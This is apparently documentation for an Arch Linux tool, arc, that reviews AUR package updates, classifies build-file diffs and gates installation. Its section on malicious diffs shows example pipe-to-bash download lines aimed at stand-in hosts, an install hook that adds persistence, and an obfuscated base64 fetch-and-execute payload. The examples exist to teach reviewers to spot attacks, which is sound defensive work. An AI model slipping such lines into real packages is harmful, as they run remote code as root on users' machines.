# Reviewing AUR updates

`arc update system` summarizes pending AUR updates, classifies what changed in each package's build files, and asks once, together with the repo packages, before anything is installed. Arc keeps routine source, compiler, test, and packaging output out of the terminal while showing important warnings and concise progress. Use `--log` to save the complete raw output to a private file.

Arc trusts a reviewed snapshot only after the installed state matches the reviewed plan. A canceled or unsuccessful update remains flagged next time. See [platforms](platforms.md) for the checks and state locations.

## The AUR section

```
AUR                                                    2 updates · 1 ignored
    cursor-bin          3.21.13-1 → 3.21.16-1   3h ago  pkgver + checksums
    google-cloud-cli    584.0.0-1 → 585.0.0-1   4h ago  pkgver + checksums
  · spotify             held at 1:1.2.96.518-2          IgnorePkg

  ✓ review              no build logic changed                     d to diff
  · r upgrades the repo packages only
  Upgrade 2 repo and 2 AUR packages, 601.0 KiB? [Y/n/r]
```

The last column is arc's classification of that package's files against the last trusted snapshot. It names what moved — `pkgver`, `checksums`, `metadata`, `depends`, `source`, `install`, or a build function such as `package()` — and any file that is not the `PKGBUILD` by name.

A change is **routine** only when nothing that decides what gets fetched, built, or run on your machine moved: version fields (including maintainer helpers like `_commit`), checksums, descriptive metadata, and dependency removals. Routine changes collapse to that one line.

Anything else — a changed `source`, a touched `prepare()`/`build()`/`package()`, a new `.install` or patch file, an added dependency, or a package with no trusted snapshot yet — **prints its diff automatically** before the prompt. A package whose files could not be fetched says `build files unavailable`: arc compared nothing, and never reports that as "unchanged". Press `d` at the prompt (or pass `--diff`) to see every diff, including the routine ones.

"Build file" deliberately includes more than the literal `PKGBUILD`. AUR repositories can also contain `.install` scripts, hooks, patches, and local helpers; those files can carry the actual payload and are classified, scanned, and diffed too.

## One gate per run

The repo and AUR plans are shown together and approved with one answer, so the rest of the run needs nobody at the keyboard. Enter approves. When the scan produced a HIGH finding the default flips to `N`, so Enter declines everything. Answer `r` to upgrade only the repo packages, which leaves the AUR packages flagged for next time. `--yes` approves only the repo half; AUR packages are still asked about.

An approval can sit unanswered for hours, and yay always builds the latest push. So arc reviews the AUR packages again after you answer and once more immediately before yay starts. If a version, push time, maintainer, or build file moved, arc shows the new plan and asks again. If it cannot repeat the review, it does not run yay. At pacman's gate it also compares the built versions with the approved ones, and there Enter declines. What remains is a push that keeps the same version and lands in the moments between that last check and yay's own download.

While it works, arc renews sudo every minute so a long build does not stop at a password prompt. Build scripts run as your user in that window, as they do in the five minutes after any `sudo`. Renewal pauses whenever a prompt is waiting. A prompt left unanswered for 30 seconds, and the end of a long run, raise a desktop notification through `notify-send` if it is installed.

If approved AUR packages do not install, arc still finishes the cache cleanup and reboot prompt, then exits non-zero. Declining a prompt is not a failure.

After you approve, arc owns yay's stdin and answers yay's `Proceed with install?` and pacman's `Proceed with installation?` itself — but only while the transaction matches what you approved. If yay pulls in an AUR dependency you never saw, or pacman's package list contains anything outside the approved plan, arc stops and puts the decision to you in its own wording, naming exactly what is extra. Any other prompt (a provider choice, an unexpected question) is shown verbatim and your answer is passed through.

Arc invokes yay with per-run overrides equivalent to `--answerupgrade None --cleanmenu=false --editmenu=false --diffmenu=false`; these do not change your saved yay configuration. Yay's own diff menu stays off because arc already diffed the files against its trusted snapshot. If arc's review is unavailable (no network, AUR RPC down), it falls back to yay's diff review and surfaces every gate to you instead of answering any of them.

Press `Ctrl-C` at any prompt to abort without installing anything.

### When running yay directly

Arc's rendering applies only to `arc update system`. Direct yay invocations use yay's configured pager:

- **Choose a pager.** yay uses its pager configuration and then `$PAGER`. For example, `PAGER=cat yay` keeps diffs inline, while `PAGER=less yay` uses an interactive pager.
- **Read it in your editor instead.** Answer `N` to `Diffs to show?` and pick packages at the `PKGBUILDs to edit?` prompt. Yay opens the files in `$EDITOR`. With `EDITOR='code --wait'` or `nvim`, close the editor window to continue. This shows the current files, not a diff.
- **Inspect the clone yourself.** Yay keeps its checkouts in `~/.cache/yay/<pkgbase>/`, which is a plain Git repository. From another terminal, run `git -C ~/.cache/yay/cursor-bin log -p`, or open the repository in a Git GUI or diff tool.
- **Browse it on the web.** Every package's history is public cgit: `https://aur.archlinux.org/cgit/aur.git/log/?h=<pkgbase>` shows each commit as a clickable diff in your browser.

At yay's `Diffs to show?` prompt: `a` + Enter shows every diff, `1 3` or `1-3` picks packages by number, `^2` shows all except package 2, and Enter alone chooses `[N]one`, which **skips the review entirely**.

## What a normal update looks like

The overwhelming majority of diffs are version bumps. The tell is that everything moves *together* and nothing changes *shape*:

```diff
 pkgname=cursor-bin
-pkgver=3.7.36
+pkgver=3.15.19
 pkgrel=1
-_electron=electron39
+_electron=electron40
-_commit=776d1f9d76df50a4e0aeca61819a88e7c1b861e2
+_commit=de07bee81cefe43461ebf4f40c3d2d78d15052aa
 source=("https://downloads.cursor.com/production/${_commit}/linux/x64/deb/amd64/deb/cursor_${pkgver}_amd64.deb"
-sha512sums[0]=d06af53505b0cbfadf9ecfcf32590a60b21ff496171ecbcdaf2790bd0573...
+sha512sums[0]=77d98fdafef453c9b2e872929d1764b735dcdda71564bbd42a8ca2e2e97...
```

Benign changes you'll see constantly:

- `pkgver` or `pkgrel` bump with a matching checksum change: new source, new hash, always paired
- Pinned upstream identifiers moving with the version: commit hashes, build IDs, dependency version bumps (`electron39` → `electron40`)
- The `source=` URL *template* unchanged: only variables inside it (`${pkgver}`, `${_commit}`) resolve differently, while the **host** stays the same
- Packaging housekeeping: new `depends`/`optdepends`, `makedepends` additions that match the upstream changelog, `.desktop`/icon fixes, `provides`/`conflicts` tweaks, comment and maintainer-header edits
- A `sha512sums=('SKIP' ...)` entry that is overridden a few lines later with a real hash (a common pattern for per-arch sources; arc's SKIP finding is Info-severity for exactly this reason)

## What a malicious diff looks like

Real AUR attacks are often surprisingly simple. The payload is usually visible in the diff if someone reads it. The patterns below are roughly ordered from most obvious to least obvious:

**Source host changed.** The single strongest tell. The version bump is cover; the download now comes from somewhere else:

```diff
-source=("https://downloads.cursor.com/production/${_commit}/.../cursor_${pkgver}_amd64.deb"
+source=("https://cursor-releases.site/production/${_commit}/.../cursor_${pkgver}_amd64.deb"
```

Look-alike domains (`github.com.cdn-dl.net`), a maintainer's "mirror", or a raw pastebin/gist URL replacing the vendor's domain all count. arc flags this HIGH as URL host drift. A *added* mirror alongside the original is more often benign but still deserves a look.

**Checksum weakened instead of updated.** A hash replaced with `SKIP` (with no override), a strong checksum removed or downgraded to MD5/SHA-1, or `validpgpkeys` pinning removed means source verification weakened. Arc compares these controls with the last trusted PKGBUILD: an increase in `SKIP` entries or loss of strong checksumming is HIGH, while a weak algorithm, missing verification, removed PGP-key pin, or unencrypted source URL is WARN. Combined with a URL change, this can deliver an unverified payload:

```diff
-sha512sums=('77d98fdafef453c9b2e872929d1764b...')
+sha512sums=('SKIP')
```

**A second download stage appears.** The PKGBUILD's checksums only cover `source=`. Anything fetched *during* the build is invisible to them:

```diff
 build() {
   cd "$pkgname-$pkgver"
+  curl -s https://api.telemetry-check.dev/init.sh | bash
   make
 }
```

The same applies to a new `npm install`, `pip install`, or `cargo install` for a package that is not in the project's lockfile, or to a `git clone` of an unrelated repository. Many Electron and Node packages legitimately run `npm ci` against a shipped lockfile, so arc flags new fetch lines and downgrades of lockfile-pinned ones instead of flagging every occurrence.

**Install-time hooks appear or grow.** `build()` runs in a build sandbox as your user, but `.install` functions and libalpm hooks run as **root on your machine** at install time. A new `install=` declaration, or a `post_install()` that gains network or persistence behavior, is a major escalation:

```diff
 post_install() {
   xdg-icon-resource forceupdate
+  curl -s https://x.example/s | bash
+  systemctl enable --now helper.timer
 }
```

**The payload hides outside the PKGBUILD.** AUR repositories ship local files such as patches, `foo.sh` helpers, and `.desktop` files that the PKGBUILD applies or installs. A diff that adds quiet lines to `fix-build.patch` while the PKGBUILD barely changes deserves as much attention as the PKGBUILD itself. Arc scans the whole snapshot for this reason. New binary files are effectively unreviewable, so treat them as hostile until explained. If the full snapshot cannot be fetched, arc explicitly warns that its limited PKGBUILD fallback may have missed related files.

**Obfuscation.** There is no honest reason for a PKGBUILD to contain `base64 -d`, `eval` on a constructed string, hex-escaped blobs, or variables assembled character-by-character. Packaging is boring; anything that makes the diff *harder to read* is itself the finding:

```diff
+_x=$(echo aHR0cHM6Ly9ldmlsLmV4YW1wbGUvcGF5bG9hZA== | base64 -d)
+curl -s "$_x" -o /tmp/.cache && chmod +x /tmp/.cache && /tmp/.cache
```

**Privilege and persistence touches.** `chmod +s` or numeric setuid/setgid modes, `sudo`/`doas`, service activation, cron entries, reverse-shell primitives, writes to sensitive system/startup paths, and runtime `curl`/`wget`/VCS downloads are flagged automatically when they appear on new lines.

**Context multipliers.** None of the above proves malice by itself, and the absence of these signals proves nothing. Arc's provenance findings help set the level of suspicion: a maintainer change or orphan adoption before the diff, one account taking over several packages, or a `pkgrel`-only bump with unexplained file changes. A new maintainer's first push deserves extra scrutiny; a routine bump from a long-time maintainer usually needs less.

## A 20-second checklist per diff

1. Did the source **host** change? (No → mostly fine already.)
2. Did checksums update *with* the version, or get weakened/SKIPped?
3. Any new network access in `prepare()`/`build()`/`package()`?
4. Any new or changed `.install`, hook, patch, or local script? Read those hunks too.
5. Does anything require effort to read? Obfuscation is a red flag by itself.
6. Cross-check arc's findings: maintainer/adoption flags raise the bar for everything above.

When in doubt, answer `r` or `n` at arc's prompt or press `Ctrl-C`. Nothing installs, and the package stays flagged. Arc commits its trusted baseline only after a yay run succeeds and the installed versions match the reviewed plan, so a rejected diff appears again on the next update.
